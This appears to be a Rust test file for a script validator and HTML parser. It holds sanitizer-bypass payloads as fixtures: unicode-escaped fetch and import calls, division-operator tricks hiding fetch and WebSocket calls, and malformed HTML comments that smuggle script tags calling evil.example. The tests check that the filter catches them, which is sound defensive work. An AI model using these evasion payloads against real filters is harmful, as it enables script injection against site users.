use super::validate_script;
use crate::html::Document;

#[test]
fn validate_script_blocks_unicode_escapes_and_postfix_division_bypasses() {
    for payload in [
        r#"\u0066etch("https://evil.example")"#,
        r#"f\u0065tch("https://evil.example")"#,
        r#"\u{66}etch("https://evil.example")"#,
        r#"const x = a++ / fetch("https://evil.example") / 1;"#,
        r#"const x = a-- / WebSocket("wss://evil.example") / 1;"#,
        r#"\u0069mport("https://evil.example/mod.js")"#,
    ] {
        assert!(
            validate_script(payload).is_err(),
            "expected validate_script to reject: {payload}"
        );
    }
    assert!(validate_script("const x = /fetch/g; const y = a++ / 2;").is_ok());
}

#[test]
fn html_parser_exposes_script_after_abrupt_or_bang_closed_comments() {
    for html in [
        "<!--><script>fetch('https://evil.example')</script><!-- -->",
        "<!---><script>fetch('https://evil.example')</script><!-- -->",
        "<!-- ok --!><script>fetch('https://evil.example')</script><!-- -->",
    ] {
        let doc = Document::parse(html);
        let has_script = doc
            .elements_in_order(Document::ROOT)
            .into_iter()
            .any(|node| doc.tag_name(node) == Some("script"));
        assert!(
            has_script,
            "expected <script> element to be parsed in: {html}"
        );
    }
}
